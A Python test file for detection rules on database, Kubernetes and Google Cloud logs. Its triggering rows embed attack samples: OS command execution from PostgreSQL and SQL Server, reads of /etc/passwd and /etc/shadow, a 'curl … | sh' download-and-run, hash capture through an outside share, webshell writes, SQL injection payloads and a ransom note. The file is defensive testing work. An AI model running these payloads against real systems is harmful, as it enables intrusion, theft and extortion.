"""Databases, Kubernetes events, workflow servers and more of Google Cloud (config/sigma-cloud): each rule fires on its act, and
stays quiet on the ordinary act beside it.

Before 2026-12-27 nothing read the log of a database server: no user, no address and no statement came out of a
PostgreSQL line, so neither a rule nor the sign-in counters ran on it."""
import json
import os
import re
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
_optional_deps.stub("markupsafe", "werkzeug", "werkzeug.utils")

import yaml  # noqa: E402
import test_gcp_audit_rules as G  # noqa: E402  its builders of Google Cloud and Kubernetes rows
import test_chain_rules  # noqa: E402  the chains of config/sigma-cloud/intact_chains.yml have their examples there
from _engine import X, S, lib  # noqa: E402

OUTSIDE, INSIDE = "203.0.113.5", "10.4.0.7"


def _at(at):
    return f"2026-01-01 18:{at // 60:02d}:{at % 60:02d}.083 UTC"


def pg(said, level="LOG", user="app", db="shop", host=INSIDE, at=0):
    """One line of PostgreSQL, as Google Cloud SQL sends it"""
    return {"insertId": f"i{at}", "logName": "projects/p/logs/cloudsql.googleapis.com%2Fpostgres.log", "timestamp": f"2026-01-01T18:{at // 60:02d}:{at % 60:02d}Z", "severity": "INFO",
            "resource": {"type": "cloudsql_database", "labels": {"database_id": "p:main", "project_id": "p"}},
            "textPayload": f"{_at(at)} [{4000 + at}]: [1-1] db={db},user={user},host={host} {level}:  {said}"}


def sql(statement, **k):
    return pg("statement: " + statement, **k)


def error(said, **k):
    return pg(said, "ERROR", **k)


def login(user="app", app="", **k):
    return pg(f"connection authorized: user={user} database=shop" + (f" application_name={app}" if app else "") + " SSL enabled (protocol=TLSv1.3)", user=user, **k)


def my(statement, user="app", host=INSIDE):
    """A statement in the audit log of MySQL (MariaDB's plugin, RDS), in CloudWatch"""
    return {"timestamp": 1767290421000, "logGroup": "/aws/rds/instance/shop/audit", "message": f"20260101 18:00:21,ip-10-0-0-1,{user},{host},12,345,QUERY,shop,'" + statement.replace("'", "\\'") + "',0"}


def ms(statement, user="app", host=INSIDE):
    """A statement in the audit of Azure SQL / SQL Server"""
    return {"TimeGenerated": "2026-01-01T18:00:21Z", "Category": "SQLSecurityAuditEvents", "action_id_s": "BCM ", "action_name_s": "BATCH COMPLETED", "succeeded_s": "true",
            "server_principal_name_s": user, "client_ip_s": host, "database_name_s": "shop", "statement_s": statement}


def ms_log(said):
    return {"textPayload": f"2026-01-01 18:00:21.08 spid51      {said}", "timestamp": "2026-01-01T18:00:21Z", "logName": "projects/p/logs/cloudsql.googleapis.com%2Fsqlserver.err"}


def mongo(msg, c="COMMAND", **attr):
    return {"t": {"$date": "2026-01-01T18:00:21.083+00:00"}, "s": "I", "c": c, "id": 1, "ctx": "conn7", "msg": msg, "attr": attr}


def redis(said):
    return {"text": f"1234:M 01 Jan 2026 18:00:21.083 # {said}", "timestamp": "2026-01-01T18:00:21Z"}


def monitor(*words, host=INSIDE):
    return {"text": f"1767290421.107412 [0 {host}:60866] " + " ".join(f'"{w}"' for w in words), "timestamp": "2026-01-01T18:00:21Z"}


def many(n, make):
    return [make(i) for i in range(n)]


NGINX = "nginx.ingress.kubernetes.io/"
AUTH = {NGINX + "auth-url": "https://login.example.org/auth"}
SITE = "networking.k8s.io/v1/namespaces/shop/ingresses/"


def ingress(verb, notes=None, name="web", host="shop.example.org", day=None, **k):
    """A change of a web site of the cluster. day: when it was made (the log is of 2026-12-20)"""
    spec = {} if verb == "patch" else {"spec": {"rules": [{"host": host, "http": {"paths": [{"path": "/", "backend": {"service": {"name": name}}}]}}]}}
    r = G.gke(verb, SITE + name, {"metadata": {"annotations": notes or {}}, **spec}, **k)
    if day:
        r["protoPayload"]["response"] = {"metadata": {"creationTimestamp": f"2026-12-{day}T08:00:00Z"}}
    return r


def event(reason, message, kind="Pod", name="web-7d9c5b8f6d-x2x4z", ns="shop"):
    """What a cluster reports, in Google's log"""
    return {"insertId": "e", "logName": "projects/p/logs/events", "timestamp": "2026-12-20T10:00:00Z", "severity": "WARNING", "resource": {"type": "k8s_pod", "labels": {"project_id": "p"}},
            "jsonPayload": {"apiVersion": "v1", "kind": "Event", "type": "Warning", "reason": reason, "message": message, "involvedObject": {"kind": kind, "namespace": ns, "name": name}}}


def kubectl(row):
    """The same event from kubectl get events -o json, and with the names of events.k8s.io/v1"""
    e = {**row["jsonPayload"], "lastTimestamp": row["timestamp"]}
    return e, {"kind": "Event", "eventTime": row["timestamp"], "reason": e["reason"], "note": e["message"], "regarding": e["involvedObject"], "type": "Warning"}


def csql(method, req=None, **k):
    return G.gcp("cloudsql." + method, "cloudsql.googleapis.com", "projects/proj/instances/main", req=req, **k)


def web(path, ip=OUTSIDE, method="POST", status="200"):
    return {"date": "2026-01-01", "time": "18:00:21", "cs-method": method, "cs-uri-stem": path, "sc-status": status, "c-ip": ip}


def table(name, at=0, **k):
    return G.gcp("google.cloud.bigquery.v2.JobService.InsertJob", "bigquery.googleapis.com", f"projects/proj/datasets/d/tables/{name}", at=at, metadata={"tableDataRead": {"reason": "JOB"}}, **k)


def job(kind, **k):
    return G.gcp("google.cloud.bigquery.v2.JobService.InsertJob", "bigquery.googleapis.com", "projects/proj/jobs/j", metadata={"jobChange": {"job": {"jobConfig": {"type": kind}}}}, **k)


def perimeter(method, at=0):
    r = G.gcp(method, "storage.googleapis.com", at=at, code=7)
    r["protoPayload"]["status"]["message"] = "Request is prohibited by organization's policy. vpcServiceControlsUniqueIdentifier: x"
    return r


SA, FLAGS = G.SA, lambda v: {"body": {"settings": {"databaseFlags": [{"name": "log_statement", "value": v}]}}}  # noqa: E731
CLUSTER = lambda **u: G.gcp("google.container.v1.ClusterManager.UpdateCluster", "container.googleapis.com", req={"update": u})  # noqa: E731
NOTE = "INSERT INTO readme VALUES ('All your data is backed up. You must pay 0.01 BTC to bc1x to recover it')"
# title: (rows that must give it, rows of ordinary work that must not)
RULES = {
    "Token Without a Signature Sent to a Web Server": ([{'time': '2026-12-20T10:00:00Z', 'c-ip': '203.0.113.9', 'cs-method': 'GET', 'cs-uri-stem': '/api/me', 'cs-uri-query': 'hint=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.e30.', 'sc-status': '200'}], [{'time': '2026-12-20T10:00:00Z', 'c-ip': '203.0.113.9', 'cs-method': 'GET', 'cs-uri-stem': '/api/me', 'cs-uri-query': 'hint=eyJhbGciOiJIUzI1NiJ9.e30.abc', 'sc-status': '200'}]),
    "PostgreSQL Ran a Command of the Operating System": (
        [sql("COPY t FROM PROGRAM 'id'"), sql("create temp table x(a text); copy x from program 'uname -a'"), error("must be superuser or have privileges of the pg_execute_server_program role to COPY to or from an external program"),
         sql("CREATE FOREIGN TABLE f (a text) SERVER s OPTIONS (program 'id', format 'csv')"), error('program "id" failed')],
        [sql("COPY public.orders (id, name) FROM stdin"), sql("INSERT INTO docs VALUES ('copy t from program ''id''')"), sql("select * from copy_jobs where program = 'x' or name = 'from program'")]),
    "PostgreSQL Function That Can Start Programs": (
        [sql("CREATE FUNCTION r(c text) RETURNS text AS $$ import os; return os.popen(c).read() $$ LANGUAGE plpython3u"), sql("create or replace function s(text) returns int as '/tmp/x.so', 's' language 'c' strict"), sql("DO LANGUAGE plperlu $$ system('id') $$")],
        [sql("CREATE FUNCTION add(a int, b int) RETURNS int AS $$ select a+b $$ LANGUAGE sql"), sql("CREATE FUNCTION h(text) RETURNS text AS '$libdir/pgcrypto', 'h' LANGUAGE C"), sql("create function t() returns trigger as $$ begin execute 'x'; end $$ language plpgsql")]),
    "PostgreSQL Function in a Language Without Limits": ([sql("create extension if not exists plpython3u"), sql("CREATE FUNCTION f() RETURNS int AS $$ return 1 $$ LANGUAGE plpython3u")], [sql('CREATE EXTENSION IF NOT EXISTS "uuid-ossp"'), sql("create extension plpgsql")]),
    "PostgreSQL Read a Secret File of the Server": ([sql("select pg_read_file('/etc/passwd')"), sql("COPY x FROM '/var/lib/postgresql/.ssh/id_rsa'"), sql("select lo_import('/etc/shadow')")], [sql("COPY orders FROM '/data/import/orders.csv' CSV"), sql("select pg_ls_dir('pg_wal')")]),
    "PostgreSQL Read a File of the Server": ([sql("select pg_read_file('postgresql.conf')")], [sql("select pg_ls_dir('pg_wal')"), sql("select pg_size_pretty(pg_database_size('shop'))")]),
    "PostgreSQL Wrote a File on the Server": ([sql("select lo_export(12345, '/tmp/x.so')"), sql("copy (select '<?php') to '/var/www/html/a.php'")], [sql("COPY orders TO stdout"), sql("COPY orders TO '/data/export/orders.csv' CSV"), sql("select lo_unlink(1)")]),
    "PostgreSQL Password Hashes Read": ([sql("SELECT usename, passwd FROM pg_shadow"), sql("select * from pg_catalog.pg_authid")],
                                        [sql("SELECT usename, passwd FROM pg_shadow WHERE usename=$1"), sql("select rolname from pg_roles"), sql("select count(1) from pg_authid")]),
    "PostgreSQL Administrator Rights Given": ([sql("ALTER ROLE bob WITH SUPERUSER"), sql("grant pg_read_server_files to bob"), sql('GRANT "rds_superuser" TO bob')], [sql("CREATE ROLE bob NOSUPERUSER LOGIN"), sql("GRANT SELECT ON orders TO bob"), sql("grant reader to bob")]),
    "PostgreSQL Audit or Statement Logging Turned Off": ([sql("alter system set log_statement = 'none'"), sql("SET pgaudit.log TO ''"), sql("ALTER ROLE bob SET log_statement TO none"), pg('parameter "log_connections" changed to "off"')],
                                                         [sql("alter system set log_statement = 'all'"), sql("set statement_timeout = 0"), sql("set log_min_messages = 'warning'"), pg('parameter "log_statement" changed to "ddl"')]),
    "PostgreSQL Setting That Runs Code Changed": ([sql("ALTER SYSTEM SET archive_command = 'cp %p /a/%f'"), sql("alter role bob set session_preload_libraries = 'x'")], [sql("ALTER SYSTEM SET work_mem = '64MB'"), sql("alter role bob set search_path = 'a'")]),
    "PostgreSQL Setting Runs a Downloaded or Hidden Command": ([sql("ALTER SYSTEM SET archive_command = 'curl http://203.0.113.5/a | sh'")], [sql("ALTER SYSTEM SET archive_command = 'wal-push %p'")]),
    "PostgreSQL Connects to Another Server From a Statement": ([sql("select * from dblink('host=203.0.113.5 user=a', 'select 1') as t(a int)")], [sql("select 1")]),
    "PostgreSQL Process Stopped by a Memory Error": ([pg("server process (PID 77) was terminated by signal 11: Segmentation fault")], [pg("server process (PID 77) was terminated by signal 9: Killed")]),
    "Database Deleted": ([sql("DROP DATABASE shop"), my("drop database shop"), ms("DROP DATABASE [shop]"), mongo("dropDatabase - starting", db="shop"), sql("drop schema public cascade")],
                         [sql("DROP DATABASE IF EXISTS test_shop"), sql("drop database shop_test"), sql("drop schema dbt_pr_7 cascade"), sql("drop table a"), mongo("dropDatabase - starting", db="shop_test")]),
    "Test Database or Schema Deleted": ([sql("DROP DATABASE IF EXISTS test_shop"), sql("drop schema dbt_pr_7 cascade"), mongo("dropDatabase - starting", db="shop_test")], [sql("drop database shop"), sql("drop index test_x")]),
    "Many Database Tables Deleted": ([many(20, lambda i: sql(f"DROP TABLE orders{i}x", at=i))][0], [*many(30, lambda i: sql(f"DROP TABLE IF EXISTS tmp_{i}", at=i)), *many(30, lambda i: sql("DROP TABLE a", at=i))]),
    "Ransom Note Written to a Database": ([sql("CREATE TABLE README_TO_RECOVER_YOUR_DATA (id int)"), sql(NOTE), my("create database PLEASE_READ_ME_XYZ"), mongo("createCollection", c="STORAGE", namespace="READ_ME_TO_RECOVER_YOUR_DATA.README")],
                                          [sql("create table recovery_codes (id int)"), sql("create table warnings (id int)"), sql("insert into prices values ('btc', 1, 'pay')"), sql("create table readme_files (id int)"), mongo("createCollection", namespace="shop.orders")]),
    "Database Copied From the Internet With a Dump Tool": ([login("bob", "pg_dump", host=OUTSIDE), mongo("client metadata", c="NETWORK", remote=OUTSIDE + ":5", doc={"application": {"name": "mongodump"}})], [login("bob", "pg_dump"), login("bob", "psql", host=OUTSIDE)]),
    "Database Copied With a Dump Tool": ([login("bob", "pg_dump"), my("SELECT /*!40001 SQL_NO_CACHE */ * FROM `orders`")], [login("bob", "psql"), login("bob", "pg_dump", host=OUTSIDE)]),
    "Database Account Created or Its Password Changed": ([sql("CREATE USER eve PASSWORD 'x'"), my("CREATE USER 'eve'@'%' IDENTIFIED BY 'x'"), sql("alter role bob with password 'x'")], [sql("alter role bob set search_path to a"), sql("create table users (a int)")]),
    "Administrator of the Database Signed In From the Internet": (
        [{"textPayload": f"2026-01-01T18:00:21.083123Z\t   12 Connect\troot@{OUTSIDE} on shop using TCP/IP", "timestamp": "2026-01-01T18:00:21Z", "logName": "projects/p/logs/cloudsql.googleapis.com%2Fmysql-general.log"}], [login("app", host=OUTSIDE)]),
    "PostgreSQL Administrator Signed In From the Internet": ([login("postgres", host=OUTSIDE)], [login("postgres"), login("app", host=OUTSIDE)]),
    "Database Does Not Let This Address In": ([pg(f'no pg_hba.conf entry for host "{OUTSIDE}", user "postgres", database "postgres", no encryption', "FATAL", "", "", OUTSIDE)], [login()]),
    "One Address Tried Many Accounts or Databases Not Open to It": (
        many(5, lambda i: pg(f'no pg_hba.conf entry for host "{OUTSIDE}", user "u{i}", database "postgres", no encryption', "FATAL", at=i)), many(40, lambda i: pg(f'no pg_hba.conf entry for host "{INSIDE}", user "app", database "shop", no encryption', "FATAL", at=i))),
    "Database Refused Many Different Objects to One Account": (many(10, lambda i: error(f"permission denied for table t{i}", at=i)), many(60, lambda i: error(f"permission denied for table t{i % 3}", at=i))),
    "Many Names Tried That the Database Does Not Have": (many(30, lambda i: error(f'relation "t{i}" does not exist at character 15', at=i)), many(60, lambda i: error(f'relation "t{i % 5}" does not exist at character 15', at=i))),
    "SQL Injection in a Database Statement": (
        [sql("select name from items where id = 1 UNION ALL SELECT version(),NULL-- "), pg("select name from items where id = 1 union select usename, passwd from pg_shadow--", "STATEMENT"), sql("select 1 where a = 1 AND 5=(SELECT 5 FROM PG_SLEEP(5))"),
         sql("select 1 where a = 1 and case when (1=1) then pg_sleep(5) else 1 end"), my("select * from a where id = 1 AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)"), my("select 1 and extractvalue(1, concat(0x7e, version()))"),
         ms("select * from a where id = 1; IF (1=1) WAITFOR DELAY '0:0:5'--"), sql("select 1 where a = CAST((CHR(113)||CHR(122)||CHR(107)||CHR(113))||(select 1)::text as numeric)")],
        [sql("select a from x union all select a from y"), sql("select n.nspname from pg_catalog.pg_class c union select 1"), sql("select pg_sleep(1)"), my("DO SLEEP(1)"), ms("WAITFOR DELAY '00:00:05'"), sql("-- report\n select case when a then 1 else 2 end from t")]),
    "SQL Statement That Is Always True": ([sql("select * from users where name = '' OR '1'='1'"), my("select * from users where id = 5 or 1=1")], [sql("select * from users where 1=1 and a = 2"), sql("select * from users where a = 1 or b = 1"), sql("select 1 where x or '1' = '2'"), sql("select 1 where x or 1=12")]),
    "Data Sent Out in a Database Error": ([error('invalid input syntax for type integer: "PostgreSQL 14.10 on x86_64-pc-linux-gnu"'), error('invalid input syntax for type numeric: "qzkxq1qvbpq"')], [error('invalid input syntax for type integer: "abc"'), error('invalid input syntax for type uuid: "undefined"')]),
    "SQL Error That an Injection Test Gives": ([error("""unterminated quoted string at or near "'" at character 40"""), error("each UNION query must have the same number of columns"), error('invalid input syntax for type integer: "1\'"')],
                                               [error('syntax error at or near "form" at character 10'), error('invalid input syntax for type integer: "abc"'), error('duplicate key value violates unique constraint "a"')]),
    "Many Different SQL Errors That an Injection Test Gives": (
        [error(s, at=i) for i, s in enumerate(["unterminated quoted string at or near \"'\"", "each UNION query must have the same number of columns", "UNION types integer and text cannot be matched", "ORDER BY position 9 is not in select list",
                                               'invalid input syntax for type integer: "1 and 1=1"'])], many(50, lambda i: error("unterminated quoted string at or near \"'\"", at=i))),
    "MySQL Planted a File on the Server": ([my("select '<?php' into outfile '/var/www/html/a.php'"), my("select 0x7f into dumpfile '/usr/lib/mysql/plugin/u.so'"), my("set global general_log_file = '/var/www/html/a.php'")], [my("select a from b into outfile '/data/export/b.csv'"), my("set global general_log_file = '/var/log/mysql/general.log'")]),
    "MySQL Wrote Data to a File on the Server": ([my("select a from b into outfile '/data/export/b.csv'")], [my("select a from b")]),
    "MySQL Read a Secret File of the Server": ([my("select load_file('/etc/passwd')"), my("load data infile '/etc/passwd' into table x"), my("select load_file(0x2f6574632f706173737764)")], [my("load data local infile '/data/a.csv' into table x")]),
    "MySQL Read a File of the Server": ([my("select load_file('/data/a.png')")], [my("select file from a")]),
    "MySQL Function From a Library Added": ([my("create function sys_exec returns int soname 'u.so'"), my("select sys_eval('id')")], [my("create function f(a int) returns int deterministic return a")]),
    "MySQL Audit Turned Off": ([my("SET GLOBAL server_audit_logging = OFF"), my("uninstall plugin server_audit")], [my("set global server_audit_logging=ON"), my("set sql_log_bin=0")]),
    "MySQL All Rights Given": ([my("GRANT ALL PRIVILEGES ON *.* TO 'eve'@'%'"), my("grant file on *.* to eve")], [my("GRANT ALL PRIVILEGES ON `shop`.* TO 'app'@'%'"), my("grant select on *.* to 'reader'@'%'")]),
    "MySQL Password Hashes Read": ([my("select user, authentication_string from mysql.user")], [my("select user, host from mysql.user")]),
    "SQL Server Password Hashes Read": ([ms("SELECT name, password_hash FROM sys.sql_logins"), ms("select LOGINPROPERTY(name, 'PasswordHash') from sys.server_principals")],
                                        [ms("SELECT name, is_disabled FROM sys.sql_logins"), ms("select LOGINPROPERTY(name, 'DaysUntilExpiration') from sys.sql_logins")]),
    "SQL Server Ran a Command of the Operating System": ([ms("EXEC master..xp_cmdshell 'whoami'"), ms("exec [master].[dbo].[xp_cmdshell] N'dir'"), ms_log("Using 'xplog70.dll' version '2019.150.2000' to execute extended stored procedure 'xp_cmdshell'. This is an informational message only")],
                                                         [ms("select * from audit where text like '%xp_cmdshell %'"), ms_log("Using 'xpstar.dll' version '2019.150.2000' to execute extended stored procedure 'xp_readerrorlog'.")]),
    "SQL Server Option That Runs Commands Turned On": ([ms_log("Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install."), ms("EXEC sp_configure 'Ole Automation Procedures', 1")],
                                                       [ms_log("Configuration option 'xp_cmdshell' changed from 1 to 0. Run the RECONFIGURE statement to install."), ms_log("Configuration option 'max server memory (MB)' changed from 0 to 1."), ms("exec sp_configure 'xp_cmdshell'")]),
    "SQL Server Option for Program Code Turned On": ([ms_log("Configuration option 'clr enabled' changed from 0 to 1. Run the RECONFIGURE statement to install."), ms("alter database shop set trustworthy on")], [ms("alter database shop set recovery simple")]),
    "SQL Server OLE Object Used": ([ms("exec sp_OACreate 'WScript.Shell', @s out")], [ms("exec sp_who2")]),
    "SQL Server Sent to a Network Share to Get Its Password Hash": ([ms(r"exec master..xp_dirtree '\\203.0.113.5\a'"), ms(r"exec xp_fileexist N'\\203.0.113.5\a'")], [ms(r"exec xp_dirtree 'C:\Backup', 1, 1")]),
    "SQL Server Program Code or Registry Changed From SQL": ([ms("create assembly a from 0x4D5A with permission_set = unsafe"), ms("exec sp_add_jobstep @job_name = 'x', @subsystem = 'CMDEXEC', @command = 'x'"), ms("exec xp_regwrite 'HKEY_LOCAL_MACHINE', 'a'")], [ms("exec xp_regread 'HKEY_LOCAL_MACHINE', 'a'"), ms("exec sp_add_jobstep @subsystem = 'TSQL'")]),
    "SQL Server Administrator Role Given": ([ms("ALTER SERVER ROLE [sysadmin] ADD MEMBER [eve]"), ms("exec sp_addsrvrolemember 'eve', 'sysadmin'")], [ms("ALTER ROLE db_datareader ADD MEMBER eve")]),
    "SQL Server Audit Turned Off": ([ms("ALTER SERVER AUDIT [a] WITH (STATE = OFF)")], [ms("ALTER SERVER AUDIT [a] WITH (STATE = ON)")]),
    "MongoDB Runs Without Access Control": ([mongo("Access control is not enabled for the database. Read and write access to data and configuration is unrestricted", c="CONTROL")], [mongo("Waiting for connections", c="NETWORK")]),
    "Redis Told to Write Into a System Folder": ([monitor("CONFIG", "SET", "dir", "/var/spool/cron/"), redis("Failed opening the temp RDB file root (in server root dir /etc/cron.d) for saving: Permission denied")], [monitor("config", "set", "maxmemory", "1gb"), monitor("config", "set", "dir", "/data"), redis("DB saved on disk")]),
    "Redis Module Loaded From a Temporary Folder": ([redis("Module 'system' loaded from /tmp/exp.so"), monitor("MODULE", "LOAD", "/tmp/exp.so")], [redis("Module 'search' loaded from /opt/redis-stack/lib/redisearch.so")]),
    "Redis Told to Copy From Another Server": ([redis("REPLICAOF 203.0.113.5:6379 enabled (user request from 'id=5 addr=203.0.113.9:5 laddr=10.0.0.1:6379 fd=8 name= age=0')")], [redis("REPLICAOF 10.0.0.2:6379 enabled (user request from 'id=5 addr=10.0.0.3:5 name=sentinel-1f-cmd age=0')"), redis("MASTER MODE enabled")]),
    "Redis Reports a Possible Attack": ([redis("Possible SECURITY ATTACK detected. It looks like somebody is sending POST or Host: commands to Redis.")], [redis("Connection accepted")]),
    "Redis Script Left Its Sandbox": ([monitor("EVAL", "local io_l = package.loadlib('/usr/lib/liblua.so', 'luaopen_io')", "0")], [monitor("EVAL", "return redis.call('get', KEYS[1])", "1", "a")]),
    "Redis All Data Deleted": ([monitor("FLUSHALL")], [monitor("GET", "flushall")]),
    # -- Kubernetes
    "Kubernetes Login Removed From a Web Site": (
        [ingress("patch", {NGINX + "auth-type": None, NGINX + "auth-secret": None}), G.as_audit(ingress("patch", {NGINX + "auth-url": None})), ingress("update", {NGINX + "auth-type": "none"}),
         G.gke("patch", SITE + "web", [{"op": "remove", "path": "/metadata/annotations/nginx.ingress.kubernetes.io~1auth-url"}])],
        [ingress("patch", {NGINX + "auth-type": None, **AUTH}), ingress("patch", {NGINX + "proxy-body-size": None}), ingress("update", AUTH), ingress("patch", AUTH)]),
    "Kubernetes Address Limit Removed From a Web Site": ([ingress("patch", {NGINX + "whitelist-source-range": None}), ingress("patch", {NGINX + "whitelist-source-range": "0.0.0.0/0"})], [ingress("patch", {NGINX + "whitelist-source-range": "10.0.0.0/8"})]),
    "Kubernetes Admin or Job Tool Published Without a Login": (
        [ingress("create", name="airflow-web"), ingress("create", host="grafana.example.org"), G.as_audit(ingress("create", name="argocd"))],
        [ingress("create", AUTH, name="airflow-web"), ingress("create", {"kubernetes.io/ingress.class": "gce-internal"}, name="grafana"), ingress("create", name="cargo-web"), ingress("create", {NGINX + "whitelist-source-range": "10.0.0.0/8"}, name="admin"), ingress("patch", name="grafana")]),
    "Kubernetes Login Added to a Web Site That Was Open Before": ([ingress("patch", AUTH, day=11)], [ingress("patch", AUTH, day=20), ingress("create", AUTH), ingress("update", AUTH, day=11)]),
    "Kubernetes Anonymous Request for Server Data Allowed": (
        [{"kind": "Event", "apiVersion": "audit.k8s.io/v1", "auditID": "a", "verb": "get", "requestURI": "/metrics", "user": {"username": "system:anonymous"}, "sourceIPs": [OUTSIDE], "responseStatus": {"code": 200}, "requestReceivedTimestamp": "2026-12-20T10:00:00Z"}],
        [{"kind": "Event", "apiVersion": "audit.k8s.io/v1", "auditID": "a", "verb": "get", "requestURI": u, "user": {"username": "system:anonymous"}, "sourceIPs": [OUTSIDE], "responseStatus": {"code": c}, "requestReceivedTimestamp": "2026-12-20T10:00:00Z"}
         for u, c in (("/healthz", 200), ("/version", 200), ("/metrics", 403))]),
    "Kubernetes Key File of a Cloud Account in a Workload": (
        [G.gke("create", G.DEPLOY, G.template(G.pod(volumes=[{"name": "k", "secret": {"secretName": "gcp-sa-key"}}]))), G.gke("create", G.DEPLOY, G.template(G.pod({"env": [{"name": "GOOGLE_APPLICATION_CREDENTIALS", "value": "/k/key.json"}]})))],
        [G.gke("create", G.DEPLOY, G.template(G.pod(volumes=[{"name": "k", "secret": {"secretName": "web-tls"}}])))]),
    "Kubernetes Scheduled Job With a Public Image Without a Fixed Version": (
        [G.gke("create", "batch/v1/namespaces/shop/cronjobs/c", G.template(G.pod({"image": i}), True)) for i in ("bitnami/kubectl:latest", "alpine", "quay.io/x/y")],
        [G.gke("create", "batch/v1/namespaces/shop/cronjobs/c", G.template(G.pod({"image": i}), True)) for i in ("alpine:3.20", "europe-docker.pkg.dev/p/r/app", "alpine@sha256:ab")]),
    "Kubernetes Role That Can Change Running Workloads": ([G.gke("create", "rbac.authorization.k8s.io/v1/namespaces/shop/roles/r", G.role(["get", "patch"], ["deployments"], ["apps"]))], [G.gke("create", "rbac.authorization.k8s.io/v1/namespaces/shop/roles/r", G.role(["get", "list"], ["deployments"], ["apps"]))]),
    "Kubernetes Image From a Public IP Address or a Throw-Away Registry": (
        [event("Pulling", 'Pulling image "203.0.113.5:5000/x:1"'), *kubectl(event("Pulled", 'Successfully pulled image "ttl.sh/abc:1h" in 2s'))], [event("Pulling", f'Pulling image "{i}"') for i in ("10.0.0.5:5000/x:1", "nginx:1.27", "europe-docker.pkg.dev/p/r/a:1")]),
    "Kubernetes Debug Pod for a Node Started": ([event("Started", "Started container debugger", name="node-debugger-gke-main-x2x4z")], [event("Started", "Started container web")]),
    "Kubernetes Pod Refused by a Security Rule": ([event("FailedCreate", 'Error creating: pods "x" is forbidden: violates PodSecurity "restricted:latest": privileged', "ReplicaSet")], [event("FailedCreate", 'Error creating: pods "x" is forbidden: exceeded quota', "ReplicaSet")]),
    "Kubernetes Pod Waits for a Secret That Is Not There": ([event("FailedMount", 'MountVolume.SetUp failed for volume "k" : secret "gcp-key" not found')], [event("FailedMount", "Unable to attach or mount volumes: timed out")]),
    "Kubernetes Image Could Not Be Loaded": ([event("Failed", 'Failed to pull image "x:1": rpc error'), event("BackOff", 'Back-off pulling image "x:1"')], [event("BackOff", "Back-off restarting failed container web")]),
    "Kubernetes Node Lost or Short of Resources": ([event("Evicted", "The node was low on resource: memory"), event("NodeNotReady", "Node n1 status is now: NodeNotReady", "Node", "n1")], [event("NodeReady", "Node n1 status is now: NodeReady", "Node", "n1")]),
    "Kubernetes Many Failed Health Checks": (many(100, lambda i: event("Unhealthy", "Readiness probe failed", name=f"web-{i}")), many(60, lambda i: event("Unhealthy", "Readiness probe failed"))),
    # -- Google Cloud
    "GCP Many Stored Files Read by Hand": (many(300, lambda i: G.gcp("storage.objects.get", "storage.googleapis.com", f"projects/_/buckets/b/objects/{i}", at=i)),
                                           many(400, lambda i: G.gcp("storage.objects.get", "storage.googleapis.com", f"projects/_/buckets/b/objects/{i}", at=i, who=SA)) + many(400, lambda i: G.gcp("storage.objects.get", "storage.googleapis.com", "projects/_/buckets/b/objects/a", at=i))),
    "GCP Cloud SQL Database Copied or Restored by Hand": ([csql("instances.clone", {}), csql("instances.restoreBackup", {}, who=SA, key=True)], [csql("instances.clone", {}, who=SA), csql("instances.get")]),
    "GCP Cloud SQL Data Imported by Hand": ([csql("instances.import", {})], [csql("instances.import", {}, who=SA)]),
    "GCP Cloud SQL Account Created or Changed by Hand": ([csql("users.create", {})], [csql("users.list")]),
    "GCP Cloud SQL Audit or Statement Log Turned Off": ([csql("instances.update", FLAGS("none"))], [csql("instances.update", FLAGS("ddl"))]),
    "GCP Cloud SQL Backups or Delete Protection Turned Off": ([csql("instances.update", {"body": {"settings": {"deletionProtectionEnabled": False}}})], [csql("instances.update", {"body": {"settings": {"deletionProtectionEnabled": True, "backupConfiguration": {"enabled": True}}}})]),
    "GCP Many Secrets Deleted by Hand": (many(5, lambda i: G.gcp("google.cloud.secretmanager.v1.SecretManagerService.DeleteSecret", "secretmanager.googleapis.com", f"projects/1/secrets/s{i}", at=i)),
                                         many(9, lambda i: G.gcp("google.cloud.secretmanager.v1.SecretManagerService.DestroySecretVersion", "secretmanager.googleapis.com", f"projects/1/secrets/s{i}", at=i, who=SA))),
    "GCP BigQuery Data Exported by Hand": ([job("EXPORT")], [job("QUERY"), job("EXPORT", who=SA)]),
    "GCP Many BigQuery Tables Read by Hand": (many(50, lambda i: table(f"t{i}", i)), many(90, lambda i: table(f"events_202601{i:02d}", i)) + many(90, lambda i: table("t", i)) + many(90, lambda i: table(f"t{i}", i, who=SA))),
    "GCP Kubernetes Cluster Log Turned Off": ([CLUSTER(desiredLoggingService="none")], [CLUSTER(desiredLoggingService="logging.googleapis.com/kubernetes")]),
    "GCP Kubernetes Cluster Opened to Every Address": ([CLUSTER(desiredMasterAuthorizedNetworksConfig={"enabled": True, "cidrBlocks": [{"cidrBlock": "0.0.0.0/0"}]}), CLUSTER(desiredMasterAuthorizedNetworksConfig={"enabled": False})],
                                                       [CLUSTER(desiredMasterAuthorizedNetworksConfig={"enabled": True, "cidrBlocks": [{"cidrBlock": "198.51.100.0/24"}]})]),
    "GCP Request Refused by a Service Perimeter": ([perimeter("storage.objects.get")], [G.gcp("storage.objects.get", "storage.googleapis.com", code=7)]),
    "GCP Many Different Requests Refused by a Service Perimeter": (many(5, lambda i: perimeter(f"storage.x{i}.get", i)), many(50, lambda i: perimeter("storage.objects.get", i))),
    "GCP Commands Sent to Machines With OS Config": ([G.gcp("google.cloud.osconfig.v1.OsConfigService.ExecutePatchJob", "osconfig.googleapis.com", req={"x": 1})], [G.gcp("google.cloud.osconfig.v1.OsConfigService.ListPatchJobs", "osconfig.googleapis.com")]),
    "GCP Machine Given Another Service Account by Hand": ([G.compute("instances.setServiceAccount")], [G.compute("instances.setServiceAccount", who=SA), G.compute("instances.setLabels")]),
    "GCP Deployment Manager Used by Hand": ([G.gcp("v2.deploymentmanager.deployments.insert", "deploymentmanager.googleapis.com")], [G.gcp("v2.deploymentmanager.deployments.list", "deploymentmanager.googleapis.com")]),
    "GCP Tag Attached to a Resource by Hand": ([G.gcp("google.cloud.resourcemanager.v3.TagBindings.CreateTagBinding", G.CM)], [G.gcp("google.cloud.resourcemanager.v3.TagBindings.ListTagBindings", G.CM)]),
    # -- workflow servers
